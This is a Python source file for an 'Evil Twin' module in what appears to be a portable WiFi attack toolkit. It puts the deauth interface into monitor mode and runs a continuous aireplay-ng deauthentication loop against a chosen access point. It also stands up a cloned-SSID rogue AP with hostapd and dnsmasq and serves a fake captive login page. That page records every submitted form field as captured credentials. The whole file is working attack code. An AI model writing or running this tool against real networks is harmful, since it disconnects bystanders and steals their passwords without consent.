"""
Evil Twin — clone an AP, deauth its clients, and serve a captive portal.

Flow:
  SCAN  → user selects target AP from wifi_scan() results
  ATTACK → (1) iface1 monitor mode + aireplay-ng continuous deauth
            (2) iface2 managed mode + hostapd (cloned SSID) + dnsmasq (DHCP)
            (3) iptables redirect port 80/53 to captive portal HTTP server
  CREDS → scrollable table of captured credentials

All subprocess calls via ctx.hal.sys_exec(argv[]) — no shell=True.
Config files written from templates in assets/, never as inline strings.
"""
from __future__ import annotations
from flint.core.i18n import N_, ntr, tr

import http.server
import json
import threading
import time
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable


from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from pixie.screens.param_screen import ParamScreen, ParamDef
from flint.display.config import ScaledDraw, _default_font
from flint.display.theme import (
    SUCCESS,
    WARNING,
    ERROR,
    INFO,
)
from flint.ui.key_hints import ACTION_BAR_H, render_action_bar, render_key_hints, HINT_H
from pixie.keys import KEY1, KEY2
from flint.ui.primitives import draw_tool_header, HEADER_H
from pixie.widgets import ROW_H
from flint.ui.theme import Theme
from flint.ui.monitor_unavailable import MonitorGate

_ASSETS = Path(__file__).parent / "assets"

_GATEWAY_IP = "10.0.66.1"
_PORTAL_PORT = 80
_HOSTAPD_CONF = "/tmp/flint_evil_twin_hostapd.conf"
_DNSMASQ_CONF = "/tmp/flint_evil_twin_dnsmasq.conf"

_HEADER_H = HEADER_H  # ADR-0020: tracks the draw_tool_header strip height
_PAD_X = 4
_PAD_Y = 2
_ROW_H = ROW_H  # ADR-0020: tracks pixie.widgets.scrollable_table's row height

_SUCCESS_HTML = (
    "<!DOCTYPE html><html><head><meta charset=UTF-8><title>Connected</title></head>"
    "<body><h2>Connected!</h2><p>You are now online.</p></body></html>"
)
_PORTAL_HTML = (_ASSETS / "wifi_login.html").read_text(encoding="utf-8")


class _PortalHandler(http.server.BaseHTTPRequestHandler):
    capture_cb: Any = None

    def log_message(self, fmt: str, *args: object) -> None:
        pass

    def _send_html(self, body: str, code: int = 200) -> None:
        enc = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(enc)))
        self.end_headers()
        self.wfile.write(enc)

    def do_GET(self) -> None:  # noqa: N802
        captive = {
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/ncsi.txt", "/connecttest.txt",
        }
        if self.path in captive:
            self.send_response(302)
            self.send_header("Location", f"http://{_GATEWAY_IP}/")
            self.end_headers()
            return
        self._send_html(_PORTAL_HTML)

    def do_POST(self) -> None:  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        fields = dict(urllib.parse.parse_qsl(body))
        cb = self.__class__.capture_cb
        if cb is not None:
            cb(self.client_address[0], fields)
        self._send_html(_SUCCESS_HTML)


@flint_tool
class EvilTwinTool(NavigationMixin):
    id = "evil_twin"
    name = N_('Evil Twin')
    category = N_('WiFi')
    icon = chr(0xF24D)  # fa-clone
    help_text = N_('Creates a rogue AP with the same SSID as a target network.\n\n# Controls\n▲▼      Select target AP\nOK / 4  Select / start / stop\n5       Scan again (4 = Retry after an error)\nESC     Exit\n')
    dependencies = [
        Dependency(name="hostapd", required=True),
        Dependency(name="dnsmasq", required=True),
        Dependency(name="aireplay-ng", required=True),
    ]

    cli_params: list[ParamDef] = [
        ParamDef(key="ssid", label=tr('SSID'), type="string", default=""),
        ParamDef(key="bssid", label=tr('BSSID'), type="string", default=""),
        ParamDef(key="channel", label=tr('Channel'), type="int", default=6),
        ParamDef(key="deauth_iface", label=tr('Deauth Iface'), type="string", default="wlan0"),
        ParamDef(key="ap_iface", label=tr('AP Iface'), type="string", default="wlan1"),
    ]

    def __init__(self) -> None:
        self._gate = MonitorGate()
        self._view_tab = "ATTACK"    # ATTACK | CREDS, used only when in ATTACK stack level
        self._ap_list: list[dict] = []
        self._scroll = 0
        self._running = False
        self._error: str | None = None
        self._status_msg = tr("Press TAB to scan")
        self._credentials: list[dict] = []
        self._creds_scroll = 0
        self._target: dict | None = None
        self._deauth_iface: str | None = None
        self._ap_iface: str | None = None
        self._param_screen: ParamScreen | None = None
        self._http_server: http.server.HTTPServer | None = None
        self._hostapd_tpl: str | None = None
        self._dnsmasq_tpl: str | None = None
        self._ctx: Any = None
        self._lock = threading.Lock()
        # worker stop event for deauth thread
        self._stop_event = threading.Event()

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if ctx.hal.wifi_monitor_iface() is None:
            emit({"type": "line", "text": "monitor mode not available on this device"})
            return
        if self._running:
            emit({"type": "line", "text": "evil twin is already running"})
            return

        self._ctx = ctx
        self._deauth_iface = str(args.get("deauth_iface", "wlan0"))
        self._ap_iface = str(args.get("ap_iface", "wlan1"))
        self._target = {
            "ssid": str(args.get("ssid", "")),
            "bssid": str(args.get("bssid", "")),
            "channel": args.get("channel", 6),
        }
        self._credentials = []
        self._error = None
        self._stop_event.clear()
        self._running = True
        threading.Thread(target=self._attack_worker, daemon=True).start()
        emit({"type": "line", "text": f"evil twin starting: ssid={self._target['ssid']} "
                                       f"deauth_iface={self._deauth_iface} ap_iface={self._ap_iface}"})

        reported = 0
        while self._running and not should_stop():
            with self._lock:
                creds = list(self._credentials)
            for entry in creds[reported:]:
                emit({"type": "line",
                      "text": f"credential captured from {entry['ip']}: {entry['fields']}"})
            reported = len(creds)
            time.sleep(0.5)

        self._stop_attack()
        if self._error:
            emit({"type": "line", "text": f"error: {self._error}"})
        emit({"type": "result", "data": {"credentials": self._credentials}})

    # ------------------------------------------------------------------
    # Tool contract
    # ------------------------------------------------------------------

    def init(self, ctx: Any) -> None:
        self._gate.check(ctx)
        self._ctx = ctx
        self._load_templates()
        self._nav_init("CONFIG")
        self._view_tab = "ATTACK"
        self._ap_list = []
        self._scroll = 0
        self._running = False
        self._error = None
        self._status_msg = tr("Press TAB to scan")
        self._credentials = []
        self._creds_scroll = 0
        self._target = None
        self._stop_event.clear()
        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0"]
        wlan_ifaces = [i for i in ifaces if i.startswith("wlan")] or ifaces
        default_deauth = wlan_ifaces[0] if wlan_ifaces else "wlan0"
        default_ap = wlan_ifaces[1] if len(wlan_ifaces) > 1 else default_deauth
        self._param_screen = ParamScreen(
            title=tr('Evil Twin'),
            params=[
                ParamDef(
                    key="deauth_iface", label=tr('Deauth Iface'), type="iface",
                    default=default_deauth, choices=wlan_ifaces,
                    description=tr('Interface for monitor mode + deauth frames'),
                ),
                ParamDef(
                    key="ap_iface", label=tr('AP Iface'), type="iface",
                    default=default_ap, choices=wlan_ifaces,
                    description=tr('Interface for rogue AP (hostapd)'),
                ),
            ],
        )

    def deinit(self, ctx: Any) -> None:
        self._stop_attack()
        self._ctx = None

    def _load_templates(self) -> tuple[str, str]:
        """Lazily read the hostapd/dnsmasq config templates from disk.

        Reading these at module import time meant a missing asset file made
        the whole module fail to import — and Registry.discover()'s broad
        except Exception would then silently drop the tool from the registry
        (see issue #153). Reading them here, from init(), keeps that failure
        local to this tool instance instead.
        """
        if self._hostapd_tpl is None:
            self._hostapd_tpl = (_ASSETS / "hostapd_evil_twin.conf.tpl").read_text()
        if self._dnsmasq_tpl is None:
            self._dnsmasq_tpl = (_ASSETS / "dnsmasq_evil_twin.conf.tpl").read_text()
        return self._hostapd_tpl, self._dnsmasq_tpl

    def render(self, c: ScaledDraw, img, theme=None) -> None:
        if self._gate.blocked:
            self._gate.render(c, img, theme or Theme())
            return
        _t = theme or Theme()
        c.rectangle([(0, 0), (img.width, img.height)], fill=_t.bg)
        if self.current_view == "CONFIG":
            if self._param_screen:
                self._param_screen.render(c, img, _t)
        elif self.current_view == "SCAN":
            self._render_scan(c, img, _t)
        elif self._view_tab == "ATTACK":
            self._render_attack(c, img, _t)
        else:
            self._render_creds(c, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self._gate.blocked:
            return self._gate.on_key(ctx, key)
        if self.current_view == "CONFIG":
            if self._param_screen:
                result = self._param_screen.on_key(key)
                if result == "RUN":
                    v = self._param_screen.values
                    self._deauth_iface = str(v.get("deauth_iface", "wlan0"))
                    self._ap_iface = str(v.get("ap_iface", "wlan0"))
                    self._nav_push("SCAN")
                elif key == "BACK":
                    return self._nav_pop()
            return None
        if self.current_view == "SCAN":
            if key == "BACK":
                return self._nav_pop()
            self._on_key_scan(ctx, key)
        elif self._view_tab == "ATTACK":
            return self._on_key_attack(ctx, key)
        else:
            self._on_key_creds(ctx, key)
        return None

    # ------------------------------------------------------------------
    # Key handlers
    # ------------------------------------------------------------------

    def _on_key_scan(self, ctx: Any, key: str) -> None:
        # Slots follow the footer (ADR-0022): error → [Retry]; list → [Select, Scan].
        if key == KEY1:
            key = "SCAN" if self._error else "OK"
        elif key == KEY2:
            key = "SCAN"
        if key == "SCAN":
            threading.Thread(target=self._do_scan, daemon=True).start()
        elif key == "UP":
            self._scroll = max(0, self._scroll - 1)
        elif key == "DOWN":
            max_scroll = max(0, len(self._ap_list) - 1)
            self._scroll = min(max_scroll, self._scroll + 1)
        elif key == "OK":
            if self._ap_list:
                self._target = self._ap_list[self._scroll]
                self._nav_push("ATTACK")
                self._view_tab = "ATTACK"
                self._running = True
                self._credentials = []
                self._stop_event.clear()
                threading.Thread(target=self._attack_worker, daemon=True).start()

    def _on_key_attack(self, ctx: Any, key: str) -> str | None:
        if key == "OK":
            self._stop_attack()
        elif key == "RIGHT":
            self._view_tab = "CREDS"
            self._creds_scroll = 0
        elif key == "BACK":
            self._stop_attack()
            return self._nav_pop()
        return None

    def _on_key_creds(self, ctx: Any, key: str) -> None:
        if key == "LEFT":
            self._view_tab = "ATTACK"
        elif key == "UP":
            self._creds_scroll = max(0, self._creds_scroll - 1)
        elif key == "DOWN":
            with self._lock:
                max_offset = max(0, len(self._credentials) - 1)
            self._creds_scroll = min(max_offset, self._creds_scroll + 1)

    # ------------------------------------------------------------------
    # Rendering
    # ------------------------------------------------------------------

    def _render_header(self, c: ScaledDraw, img, title: str, _t: Theme) -> None:
        draw_tool_header(c, img, title, title_color=_t.accent, bg_color=_t.status_bg)

    def _render_scan(self, c: ScaledDraw, img, _t: Theme) -> None:
        font = _default_font(_t.font_size_xs)
        self._render_header(c, img, tr('EVIL TWIN — SCAN'), _t)

        y = _HEADER_H + _PAD_Y + 2
        msg_color = WARNING if self._status_msg == tr("Scanning...") else _t.muted
        c.text((_PAD_X, y), self._status_msg[:44], fill=msg_color, font=font)
        y += _ROW_H

        if self._error:
            c.text((_PAD_X, y), tr('ERR: {value_0}').format(value_0=self._error[:40]), fill=ERROR, font=font)
            render_action_bar(c, img, [tr('Retry')], base_centers=self._ctx.capabilities.action_slot_centers, key_labels=self._ctx.capabilities.action_slot_key_labels)   # key 4
            return

        content_bottom = img.height - ACTION_BAR_H - 1  # ADR-0023: this view always draws the action bar
        max_rows = max(1, (content_bottom - y) // _ROW_H)
        visible = self._ap_list[self._scroll: self._scroll + max_rows]

        for i, ap in enumerate(visible):
            ry = y + i * _ROW_H
            bg = _t.status_bg if i % 2 == 0 else _t.bg
            c.rectangle([(0, ry), (img.width, ry + _ROW_H - 1)], fill=bg)
            ssid_txt = ap["ssid"][:18] if ap.get("ssid") else "<hidden>"
            rssi = ap.get("rssi", ap.get("signal", "?"))
            ch = ap.get("channel", "?")
            label = tr('{ssid_txt:<18} {rssi:>4} ch{ch}').format(ssid_txt=ssid_txt, rssi=rssi, ch=ch)
            fg = _t.accent if i == 0 else _t.fg
            c.text((_PAD_X, ry + 2), label, fill=fg, font=font)

        if not self._ap_list:
            c.text((_PAD_X, y + 8), tr('No APs. Press TAB to scan.'), fill=_t.muted, font=font)

        render_action_bar(c, img, [tr('Select'), tr('Scan')], base_centers=self._ctx.capabilities.action_slot_centers, key_labels=self._ctx.capabilities.action_slot_key_labels)   # keys 4, 5

    def _render_attack(self, c: ScaledDraw, img, _t: Theme) -> None:
        font = _default_font(_t.font_size_xs)
        self._render_header(c, img, tr('EVIL TWIN — ATTACK'), _t)

        y = _HEADER_H + _PAD_Y + 4

        with self._lock:
            msg = self._status_msg
            cred_count = len(self._credentials)
            running = self._running

        target_ssid = self._target["ssid"] if self._target else "—"
        status_color = SUCCESS if running else ERROR
        status_txt = tr("RUNNING") if running else tr("STOPPED")

        c.text((_PAD_X, y), tr('Status: {status_txt}').format(status_txt=status_txt), fill=status_color, font=font)
        y += _ROW_H
        c.text((_PAD_X, y), tr('Target: {value_0}').format(value_0=target_ssid[:28]), fill=_t.fg, font=font)
        y += _ROW_H
        c.text((_PAD_X, y), msg[:44], fill=_t.muted, font=font)
        y += _ROW_H + 4

        c.line([(0, y), (img.width, y)], fill=_t.muted)
        y += 4

        cred_color = WARNING if cred_count else _t.muted
        c.text((_PAD_X, y), tr('Creds captured: {cred_count}').format(cred_count=cred_count), fill=cred_color, font=font)
        y += _ROW_H

        with self._lock:
            last = self._credentials[-1] if self._credentials else None

        if last:
            first_field = next(iter(last["fields"].items()), ("?", "?"))
            c.text((_PAD_X, y), tr('Last: {value_0}').format(value_0=str(first_field[1])[:28]), fill=INFO, font=font)

        if self._error:
            c.text((_PAD_X, img.height - HINT_H - _ROW_H - 2),
                      tr('ERR: {value_0}').format(value_0=self._error[:40]), fill=ERROR, font=font)

        action = tr('Stop') if running else tr('Back')
        render_key_hints(c, img, [("OK", action), ("►", tr('Creds')), ("ESC", tr('Stop'))], text_color=_t.muted)

    def _render_creds(self, c: ScaledDraw, img, _t: Theme) -> None:
        font = _default_font(_t.font_size_xs)
        self._render_header(c, img, tr('EVIL TWIN — CREDS'), _t)

        content_top = _HEADER_H
        content_bottom = img.height - HINT_H

        # Table header row
        c.rectangle([(0, content_top), (img.width, content_top + _ROW_H)], fill=_t.status_bg)
        c.text((_PAD_X, content_top + 2), tr('IP'), fill=_t.muted, font=font)
        c.text((80, content_top + 2), tr('FIELD'), fill=_t.muted, font=font)
        c.text((160, content_top + 2), tr('VALUE'), fill=_t.muted, font=font)
        content_top += _ROW_H

        with self._lock:
            creds = list(self._credentials)

        rows: list[tuple[str, str, str]] = []
        for entry in creds:
            ip = entry["ip"]
            for k, v in entry["fields"].items():
                rows.append((ip, k[:10], str(v)[:18]))

        max_rows = max(1, (content_bottom - content_top) // _ROW_H)
        visible = rows[self._creds_scroll: self._creds_scroll + max_rows]

        for i, (ip, field, val) in enumerate(visible):
            ry = content_top + i * _ROW_H
            bg = _t.status_bg if i % 2 == 0 else _t.bg
            c.rectangle([(0, ry), (img.width - 3, ry + _ROW_H - 1)], fill=bg)
            c.text((_PAD_X, ry + 2), ip, fill=_t.fg, font=font)
            c.text((80, ry + 2), field, fill=_t.fg, font=font)
            c.text((160, ry + 2), val, fill=WARNING, font=font)

        if not rows:
            c.text((_PAD_X, content_top + 8), tr('No credentials yet.'), fill=_t.muted, font=font)

        render_key_hints(c, img, [("◄", tr('Back')), ("▲▼", tr('Scroll'))], text_color=_t.muted)

    # ------------------------------------------------------------------
    # Scan worker
    # ------------------------------------------------------------------

    def _do_scan(self) -> None:
        with self._lock:
            self._status_msg = tr("Scanning...")
            self._error = None
        try:
            aps = self._ctx.hal.wifi_scan()
            with self._lock:
                self._ap_list = aps
                self._scroll = 0
                count = len(aps)
                self._status_msg = ntr("Found 1 AP", "Found {n} APs", count).format(
                    n=count
                )
        except Exception as exc:
            with self._lock:
                self._error = str(exc)
                self._status_msg = tr("Scan failed")

    # ------------------------------------------------------------------
    # Attack worker
    # ------------------------------------------------------------------

    def _attack_worker(self) -> None:
        try:
            self._setup_attack()
            self._serve_portal()
        except Exception as exc:
            with self._lock:
                self._error = str(exc)
                self._running = False
                self._status_msg = tr("Attack failed")
        finally:
            self._running = False

    def _setup_attack(self) -> None:
        hal = self._ctx.hal
        target = self._target
        if target is None:
            raise RuntimeError("No target selected")

        ssid = target["ssid"]
        channel = str(target.get("channel", 6) or 6)
        bssid = target.get("bssid", "")

        if not self._deauth_iface or not self._ap_iface:
            raise RuntimeError("Adapter not configured — go back to CONFIG")

        hostapd_tpl, dnsmasq_tpl = self._load_templates()

        with self._lock:
            self._status_msg = tr("Enabling monitor mode...")

        self._deauth_iface = hal.wifi_monitor_mode(self._deauth_iface)

        # Start continuous deauth in background thread
        threading.Thread(
            target=self._deauth_loop,
            args=(self._deauth_iface, bssid, channel),
            daemon=True,
        ).start()

        with self._lock:
            self._status_msg = tr("Configuring rogue AP...")

        # Write hostapd config
        hostapd_conf = hostapd_tpl.format(iface=self._ap_iface, ssid=ssid, channel=channel)
        with open(_HOSTAPD_CONF, "w") as fh:
            fh.write(hostapd_conf)

        # Write dnsmasq config
        dnsmasq_conf = dnsmasq_tpl.format(iface=self._ap_iface)
        with open(_DNSMASQ_CONF, "w") as fh:
            fh.write(dnsmasq_conf)

        hal.wifi_ap_up(self._ap_iface, f"{_GATEWAY_IP}/24")

        # Kill stale instances
        hal.sys_exec(["pkill", "-f", "hostapd"])
        hal.sys_exec(["pkill", "-f", "dnsmasq"])

        with self._lock:
            self._status_msg = tr("Starting hostapd...")

        code, out = hal.sys_exec(["hostapd", "-B", _HOSTAPD_CONF])
        if code != 0:
            raise RuntimeError(f"hostapd: {out[:80]}")

        code, out = hal.sys_exec([
            "dnsmasq",
            f"--conf-file={_DNSMASQ_CONF}",
            "--pid-file=/tmp/flint_evil_twin_dnsmasq.pid",
        ])
        if code != 0:
            raise RuntimeError(f"dnsmasq: {out[:80]}")

        hal.wifi_nat_up(self._ap_iface)

        with self._lock:
            self._status_msg = tr("AP '{ssid}' live").format(ssid=ssid)

    def _deauth_loop(self, iface: str, bssid: str, channel: str) -> None:
        hal = self._ctx.hal
        while not self._stop_event.is_set() and self._running:
            argv = ["aireplay-ng", "--deauth", "5", "-a", bssid, iface]
            hal.sys_exec(argv)

    def _serve_portal(self) -> None:
        capture_cb = self._capture_credential

        class _Handler(_PortalHandler):
            pass

        _Handler.capture_cb = capture_cb

        try:
            self._http_server = http.server.HTTPServer(("0.0.0.0", _PORTAL_PORT), _Handler)
        except OSError:
            self._http_server = http.server.HTTPServer(("0.0.0.0", 8080), _Handler)

        self._http_server.timeout = 0.5
        while self._running and not self._stop_event.is_set():
            self._http_server.handle_request()

    def _capture_credential(self, ip: str, fields: dict) -> None:
        entry = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "ip": ip,
            "fields": fields,
        }
        with self._lock:
            self._credentials.append(entry)
        if self._ctx is not None:
            key = f"cred_{len(self._credentials)}"
            self._ctx.hal.storage_set(self._ctx, self.id, key, json.dumps(entry))

    # ------------------------------------------------------------------
    # Cleanup
    # ------------------------------------------------------------------

    def _stop_attack(self) -> None:
        self._running = False
        self._stop_event.set()

        if self._http_server is not None:
            try:
                self._http_server.server_close()
            except Exception:
                pass
            self._http_server = None

        if self._ctx is None:
            return

        hal = self._ctx.hal
        hal.sys_exec(["pkill", "-f", "hostapd"])
        hal.sys_exec(["pkill", "-f", "dnsmasq"])
        hal.wifi_nat_down()

        if self._deauth_iface:
            try:
                hal.wifi_disable_monitor_mode(self._deauth_iface)
            except Exception:
                pass

        if self._ap_iface:
            hal.wifi_ap_down(self._ap_iface)

        for path in (_HOSTAPD_CONF, _DNSMASQ_CONF):
            try:
                Path(path).unlink(missing_ok=True)
            except Exception:
                pass

        with self._lock:
            self._status_msg = tr("Stopped")
